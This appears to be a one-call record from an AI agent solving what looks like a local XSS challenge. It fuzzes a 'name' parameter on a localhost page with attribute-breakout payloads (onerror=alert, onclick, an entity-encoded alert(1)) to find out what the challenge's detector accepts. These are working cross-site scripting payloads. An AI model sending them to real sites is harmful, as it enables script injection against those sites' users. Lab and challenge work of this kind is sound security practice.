# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"区分检测器是否只要求事件属性存在，还是要求字面 alert 调用","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":2,"fuzztag":true,"keyword":"solution-text","max-body-size":700,"max-requests":6,"query":{"name":"{{params(p)}}"},"timeout":10,"url":"http://127.0.0.1:33076/page","variables":{"p":["x\" onerror=1 x=\"","x\" onerror=alert x=\"","x\" onclick=1 x=\"","x\" onerror=alert\u0026#40;1\u0026#41; x=\""]}},"identifier":"oracle_minimal_probe"}
```

